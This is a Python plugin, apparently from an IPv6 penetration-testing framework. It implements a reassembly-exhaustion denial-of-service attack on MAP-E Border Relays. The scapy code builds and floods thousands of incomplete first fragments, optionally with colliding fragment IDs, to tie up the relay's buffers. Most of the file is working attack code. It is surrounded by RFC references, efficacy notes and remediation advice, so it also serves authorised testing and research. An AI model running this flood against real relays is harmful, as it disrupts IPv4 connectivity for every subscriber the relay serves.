"""MAP Border Relay reassembly DoS (survey 6.4).

Root cause: the BR must reassemble a fragmented packet before it can read the transport
port that selects the destination CE (RFC 7597 Sec 8.3.2), so - like DS-Lite and NAT64 -
it carries an inherent reassembly-exhaustion opening (RFC 7597 Sec 8.3). Fragment-ID
collisions make it worse: several BRs behind one anycast source, or hosts behind
different CEs sharing an IPv4, can emit colliding IDs (Sec 8.3.1, 8.3.3).

This floods the BR with incomplete first fragments of MAP-E packets (outer IPv6 Next
Header 4), never completed, tying up its reassembly buffers.
"""
from __future__ import annotations

import random

from scapy.layers.inet import IP, UDP
from scapy.layers.inet6 import IPv6, IPv6ExtHdrFragment
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

_IPPROTO_IPV4 = 4


class BRFragDoS(AttackPlugin):
    id = "mape-br-frag"
    name = "MAP BR reassembly DoS"
    category = "mape"
    aliases = ("map-br-frag",)
    description = (
        "Flood a MAP-E Border Relay with incomplete first fragments (Next Header 4) so it "
        "exhausts reassembly buffers it needs to read the port that selects a CE."
    )
    survey_ref = "6.4"
    rfc_refs = ("RFC 7597 Sec 8.3", "RFC 7597 Sec 8.3.2")
    efficacy = (
        "Only if the Border Relay must reassemble to read the PSID port and lacks per-source "
        "reassembly limits; bounded buffers and drop-incomplete timers mitigate."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("br", "MAP Border Relay IPv6 address (outer destination)",
                         default="2001:db8:a::1"),
            PluginOption("ce", "explicit CE MAP IPv6 source (default: computed from "
                         "--ce-prefix + --inner-src + --psid, EA-encoded per RFC 7597 Sec 5.2)",
                         default=None),
            PluginOption("ce-prefix", "the CE's MAP rule IPv6 prefix (for the default source)",
                         default="2001:db8:ce00::/40"),
            PluginOption("psid", "the CE's Port-Set ID (encoded into the default source)",
                         default=5, type=int),
            PluginOption("inner-src", "inner IPv4 source", default="198.51.100.5"),
            PluginOption("inner-dst", "inner IPv4 destination", default="203.0.113.1"),
            PluginOption("num", "number of incomplete fragmented datagrams to open",
                         default=1000, type=int),
            PluginOption("size", "fragmentable payload bytes per first fragment (multiple of 8)",
                         default=1280, type=int),
            PluginOption("collide", "reuse ONE fragment ID across all packets (ID-collision case)",
                         is_flag=True, default=False),
            PluginOption("br-mac", "explicit BR/next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        br = ctx.opt("br", "2001:db8:a::1")
        isrc = ctx.opt("inner-src", "198.51.100.5")
        ce = ctx.opt("ce") or wire.map_ce_address(
            ctx.opt("ce-prefix", "2001:db8:ce00::/40"), isrc, int(ctx.opt("psid", 5)))
        idst = ctx.opt("inner-dst", "203.0.113.1")
        num = max(1, int(ctx.opt("num", 1000)))
        size = max(8, int(ctx.opt("size", 1280)) // 8 * 8)
        collide = bool(ctx.opt("collide"))

        inner_head = bytes(IP(src=isrc, dst=idst) / UDP(sport=40000, dport=53) / Raw(b"\x00" * size))[:size]
        fixed_id = random.getrandbits(32)
        nmac = wire.peer_mac(br, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("br-mac"))
        pkts = []
        for _ in range(num):
            fid = fixed_id if collide else random.getrandbits(32)
            frag = IPv6ExtHdrFragment(id=fid, offset=0, m=1, nh=_IPPROTO_IPV4)
            pkts.append(wire.ether_for(br, src_mac, nmac) / IPv6(src=ce, dst=br) / frag / Raw(inner_head))
        return pkts

    def remediation(self) -> str:
        return (
            "Bound BR reassembly state and timeout; detect fragment-ID collisions; where "
            "possible avoid requiring reassembly to classify (RFC 7597 Sec 8.3)."
        )
